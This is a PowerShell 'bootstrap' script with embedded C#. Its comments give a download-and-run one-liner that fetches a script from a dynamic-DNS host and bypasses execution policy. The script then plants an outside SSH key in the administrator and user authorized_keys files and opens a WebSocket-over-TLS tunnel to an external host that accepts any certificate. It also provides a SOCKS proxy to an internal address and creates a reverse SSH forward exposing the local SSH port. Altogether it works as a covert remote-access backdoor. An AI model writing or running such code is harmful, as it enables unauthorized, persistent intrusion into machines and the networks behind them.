# Bootstrap script (quiet form).
# Recommended invocation: download to disk first, then run the file.
#   New-Item -ItemType Directory -Force C:\t | Out-Null
#   Invoke-WebRequest https://fundies.ddns.net:8443/b7.ps1 -OutFile C:\t\b7.ps1 -UseBasicParsing
#   powershell -ExecutionPolicy Bypass -File C:\t\b7.ps1
$ErrorActionPreference = 'Stop'

function Write-Log([string]$m) {
  $line = ('{0} {1}' -f (Get-Date -Format 'yyyy-MM-dd HH:mm:ss'), $m)
  try {
    New-Item -ItemType Directory -Force -Path 'C:\t' | Out-Null
    Add-Content -Path 'C:\t\bootstrap.log' -Value $line -Encoding Ascii
  } catch { }
  Write-Host $m
}

Write-Log 'Starting bootstrap'
$isAdmin = ([Security.Principal.WindowsPrincipal][Security.Principal.WindowsIdentity]::GetCurrent()).IsInRole([Security.Principal.WindowsBuiltInRole]::Administrator)
if (-not $isAdmin) {
  Write-Log 'ERROR: run this from an elevated (Administrator) PowerShell window.'
  exit 1
}

$blob = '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'
$adminPub = 'ssh-ed25519 AAAAC3NzaC1lZDI1NTE5AAAAIDSwoowuXGt37EM6A1tsJKjbjOE1FfhmR588cCfBAif8 admin-win2-bootstrap'

$pass = Read-Host 'Passphrase'
$raw = [Convert]::FromBase64String($blob)
$salt = New-Object byte[] 16
$iv = New-Object byte[] 16
$ct = New-Object byte[] ($raw.Length - 32)
[Array]::Copy($raw, 0, $salt, 0, 16)
[Array]::Copy($raw, 16, $iv, 0, 16)
[Array]::Copy($raw, 32, $ct, 0, $ct.Length)

$kdf = New-Object System.Security.Cryptography.Rfc2898DeriveBytes($pass, $salt, 100000)
$aes = [System.Security.Cryptography.Aes]::Create()
$aes.Key = $kdf.GetBytes(32)
$aes.IV = $iv
$aes.Mode = [System.Security.Cryptography.CipherMode]::CBC
$aes.Padding = [System.Security.Cryptography.PaddingMode]::PKCS7
$dec = $aes.CreateDecryptor()
$plain = [System.Text.Encoding]::UTF8.GetString($dec.TransformFinalBlock($ct, 0, $ct.Length))
$j = $plain | ConvertFrom-Json

New-Item -ItemType Directory -Force -Path 'C:\t' | Out-Null
icacls 'C:\t' /inheritance:r /grant:r '*S-1-5-32-544:(OI)(CI)F' '*S-1-5-18:(OI)(CI)F' "$($env:USERNAME):(OI)(CI)F" | Out-Null
if (Test-Path 'C:\t\rev.key') {
  icacls 'C:\t\rev.key' /inheritance:r /grant:r '*S-1-5-32-544:(F)' '*S-1-5-18:(F)' "$($env:USERNAME):(F)" | Out-Null
  Remove-Item -Force 'C:\t\rev.key' -ErrorAction SilentlyContinue
}
[IO.File]::WriteAllBytes('C:\t\rev.key', [Convert]::FromBase64String($j.rev))
icacls 'C:\t\rev.key' /inheritance:r /grant:r "$($env:USERNAME):(R)" | Out-Null
$pfxBytes = [Convert]::FromBase64String($j.pfx)
Write-Log 'Wrote restricted key material under C:\t'

$sshd = Get-Service sshd -ErrorAction SilentlyContinue
if (-not $sshd) {
  Write-Log 'ERROR: OpenSSH Server (sshd) is not installed on this machine.'
  exit 1
}
if ($sshd.Status -ne 'Running') {
  Write-Log 'Starting sshd'
  Start-Service sshd
} else {
  Write-Log 'sshd already running'
}

$ak = 'C:\ProgramData\ssh\administrators_authorized_keys'
New-Item -ItemType Directory -Force -Path 'C:\ProgramData\ssh' | Out-Null
if (-not (Test-Path $ak) -or -not ((Get-Content $ak -Raw) -like '*admin-win2-bootstrap*')) {
  Add-Content -Path $ak -Value $adminPub -Encoding Ascii
}
icacls $ak /inheritance:r /grant '*S-1-5-32-544:F' '*S-1-5-18:F' | Out-Null

$uakDir = Join-Path $env:USERPROFILE '.ssh'
New-Item -ItemType Directory -Force -Path $uakDir | Out-Null
$uak = Join-Path $uakDir 'authorized_keys'
if (-not (Test-Path $uak) -or -not ((Get-Content $uak -Raw) -like '*admin-win2-bootstrap*')) {
  Add-Content -Path $uak -Value $adminPub -Encoding Ascii
}
Write-Log 'Installed bootstrap public key for current user and administrators'

$csPath = 'C:\t\bridge.cs'
$cs = @'
using System;
using System.IO;
using System.Net;
using System.Net.Security;
using System.Net.Sockets;
using System.Security.Authentication;
using System.Security.Cryptography;
using System.Security.Cryptography.X509Certificates;
using System.Text;
using System.Threading;

public class WsStream : Stream {
    private Stream _inner;
    private bool _mask;
    private byte[] _buf;
    private int _pos;
    private Random _rng;

    public WsStream(Stream inner, bool mask) {
        _inner = inner;
        _mask = mask;
        _buf = new byte[0];
        _pos = 0;
        _rng = new Random();
    }

    public override bool CanRead { get { return true; } }
    public override bool CanSeek { get { return false; } }
    public override bool CanWrite { get { return true; } }
    public override long Length { get { return 0; } }
    public override long Position { get { return 0; } set { } }
    public override void Flush() { _inner.Flush(); }
    public override long Seek(long offset, SeekOrigin origin) { return 0; }
    public override void SetLength(long value) { }

    private byte[] ReadN(int n) {
        byte[] b = new byte[n];
        int got = 0;
        while (got < n) {
            int r = _inner.Read(b, got, n - got);
            if (r <= 0) return null;
            got += r;
        }
        return b;
    }

    private bool ReadFrame() {
        while (true) {
            int b1 = _inner.ReadByte();
            int b2 = _inner.ReadByte();
            if (b1 < 0 || b2 < 0) return false;
            int opcode = b1 & 0x0f;
            bool masked = (b2 & 0x80) != 0;
            long len = b2 & 0x7f;
            if (len == 126) {
                byte[] e = ReadN(2);
                if (e == null) return false;
                len = ((long)e[0] << 8) | (long)e[1];
            } else if (len == 127) {
                byte[] e = ReadN(8);
                if (e == null) return false;
                len = 0;
                for (int i = 0; i < 8; i++) len = (len << 8) | (long)e[i];
            }
            byte[] mask = masked ? ReadN(4) : null;
            if (masked && mask == null) return false;
            byte[] data = new byte[0];
            if (len > 0) {
                data = ReadN((int)len);
                if (data == null) return false;
            }
            if (masked) {
                for (int i = 0; i < data.Length; i++) data[i] ^= mask[i % 4];
            }
            if (opcode == 8) return false;
            if (opcode == 9) { SendFrame(data, 10); continue; }
            if (opcode == 10) continue;
            if (data.Length == 0) continue;
            _buf = data;
            _pos = 0;
            return true;
        }
    }

    public override int Read(byte[] buffer, int offset, int count) {
        if (_pos >= _buf.Length) {
            if (!ReadFrame()) return 0;
        }
        int n = Math.Min(count, _buf.Length - _pos);
        Array.Copy(_buf, _pos, buffer, offset, n);
        _pos += n;
        return n;
    }

    public override void Write(byte[] buffer, int offset, int count) {
        if (count <= 0) return;
        byte[] data = new byte[count];
        Array.Copy(buffer, offset, data, 0, count);
        SendFrame(data, 2);
    }

    private void SendFrame(byte[] payload, int opcode) {
        int n = payload.Length;
        byte[] hdr;
        int hlen;
        if (n < 126) {
            hdr = new byte[2];
            hlen = 2;
            hdr[1] = (byte)((_mask ? 0x80 : 0) | n);
        } else if (n <= 65535) {
            hdr = new byte[4];
            hlen = 4;
            hdr[1] = (byte)((_mask ? 0x80 : 0) | 126);
            hdr[2] = (byte)(n >> 8);
            hdr[3] = (byte)(n & 255);
        } else {
            hdr = new byte[10];
            hlen = 10;
            hdr[1] = (byte)((_mask ? 0x80 : 0) | 127);
            long l = n;
            for (int i = 9; i >= 2; i--) {
                hdr[i] = (byte)(l & 255);
                l >>= 8;
            }
        }
        hdr[0] = (byte)(0x80 | opcode);
        if (_mask) {
            byte[] mask = new byte[4];
            lock (_rng) { _rng.NextBytes(mask); }
            byte[] masked = new byte[n];
            for (int i = 0; i < n; i++) masked[i] = (byte)(payload[i] ^ mask[i % 4]);
            _inner.Write(hdr, 0, hlen);
            _inner.Write(mask, 0, 4);
            _inner.Write(masked, 0, n);
        } else {
            _inner.Write(hdr, 0, hlen);
            _inner.Write(payload, 0, n);
        }
        _inner.Flush();
    }
}

public class TBridge4 {
    private static X509Certificate2Collection _certs;

    public static void Start(byte[] pfxBytes) {
        X509Certificate2 cert = new X509Certificate2(pfxBytes, "", X509KeyStorageFlags.UserKeySet);
        _certs = new X509Certificate2Collection(cert);
        Thread t1 = new Thread(delegate() { Listen(1080, false); });
        t1.IsBackground = true;
        t1.Start();
        Thread t2 = new Thread(delegate() { Listen(18000, true); });
        t2.IsBackground = true;
        t2.Start();
    }

    private static void Listen(int port, bool toSsh) {
        TcpListener l = new TcpListener(IPAddress.Loopback, port);
        l.Start();
        while (true) {
            TcpClient c = l.AcceptTcpClient();
            Thread th = new Thread(delegate() { Handle(c, toSsh); });
            th.IsBackground = true;
            th.Start();
        }
    }

    private static void ReadExact(Stream s, int n) {
        byte[] b = new byte[n];
        int got = 0;
        while (got < n) {
            int r = s.Read(b, got, n - got);
            if (r <= 0) throw new EndOfStreamException();
            got += r;
        }
    }

    private static WsStream Upgrade(SslStream tls, string host) {
        byte[] nonce = new byte[16];
        using (RandomNumberGenerator rng = RandomNumberGenerator.Create()) { rng.GetBytes(nonce); }
        string key = Convert.ToBase64String(nonce);
        string req = "GET /tunnel HTTP/1.1\r\nHost: " + host + "\r\nUpgrade: websocket\r\nConnection: Upgrade\r\nSec-WebSocket-Key: " + key + "\r\nSec-WebSocket-Version: 13\r\n\r\n";
        byte[] rb = Encoding.ASCII.GetBytes(req);
        tls.Write(rb, 0, rb.Length);
        tls.Flush();
        byte[] all = new byte[0];
        byte[] one = new byte[1];
        while (true) {
            int r = tls.Read(one, 0, 1);
            if (r <= 0) throw new Exception("WebSocket upgrade failed: connection closed");
            byte[] next = new byte[all.Length + 1];
            Array.Copy(all, next, all.Length);
            next[all.Length] = one[0];
            all = next;
            int n = all.Length;
            if (n >= 4 && all[n - 4] == 13 && all[n - 3] == 10 && all[n - 2] == 13 && all[n - 1] == 10) break;
            if (n > 16384) throw new Exception("WebSocket upgrade response too large");
        }
        string resp = Encoding.ASCII.GetString(all);
        if (!(resp.StartsWith("HTTP/1.1 101") || resp.StartsWith("HTTP/1.0 101"))) {
            int nl = resp.IndexOf((char)10);
            string first = nl >= 0 ? resp.Substring(0, nl) : resp;
            throw new Exception("WebSocket upgrade failed: " + first);
        }
        return new WsStream(tls, true);
    }

    private static void Handle(TcpClient local, bool toSsh) {
        TcpClient remote = null;
        try {
            string host = "96-236-138-226.sslip.io";
            remote = new TcpClient(host, 443);
            SslStream tls = new SslStream(remote.GetStream(), false, delegate(object sender, X509Certificate certificate, X509Chain chain, SslPolicyErrors sslPolicyErrors) {
                Console.WriteLine("TLS server cert: " + (certificate == null ? "null" : certificate.Subject + " | issuer=" + certificate.Issuer) + " | errors=" + sslPolicyErrors);
                return true;
            });
            tls.AuthenticateAsClient(host, _certs, SslProtocols.None, false);
            Stream ssl = Upgrade(tls, host);
            if (toSsh) {
                ssl.Write(new byte[] { 5, 1, 0 }, 0, 3);
                ssl.Flush();
                ReadExact(ssl, 2);
                ssl.Write(new byte[] { 5, 1, 0, 1, 192, 168, 0, 65, 31, 64 }, 0, 10);
                ssl.Flush();
                ReadExact(ssl, 10);
            }
            NetworkStream ls = local.GetStream();
            Thread up = new Thread(delegate() {
                try { ls.CopyTo(ssl); } catch {} finally { try { remote.Close(); } catch {} }
            });
            up.IsBackground = true;
            up.Start();
            try { ssl.CopyTo(ls); } catch {}
        } catch (Exception ex) {
            Console.WriteLine("Bridge error: " + ex.Message);
        } finally {
            try { local.Close(); } catch {}
            if (remote != null) { try { remote.Close(); } catch {} }
        }
    }
}
'@
Set-Content -Path $csPath -Value $cs -Encoding Ascii
if (-not ('TBridge4' -as [type])) {
  Add-Type -Path $csPath
}
[TBridge4]::Start($pfxBytes)
Start-Sleep -Milliseconds 500
Write-Log "READY! SOCKS5 on 127.0.0.1:1080 | User: $env:USERNAME | Leave this window open..."

$sshExe = Join-Path $env:SystemRoot 'System32\OpenSSH\ssh.exe'
if (-not (Test-Path $sshExe)) { $sshExe = 'ssh.exe' }
& $sshExe -p 18000 -i 'C:\t\rev.key' -o StrictHostKeyChecking=no -o UserKnownHostsFile=NUL -o ServerAliveInterval=15 -o ExitOnForwardFailure=yes -o PreferredAuthentications=publickey -o BatchMode=yes -N -R '127.0.0.1:22222:127.0.0.1:22' greg@127.0.0.1
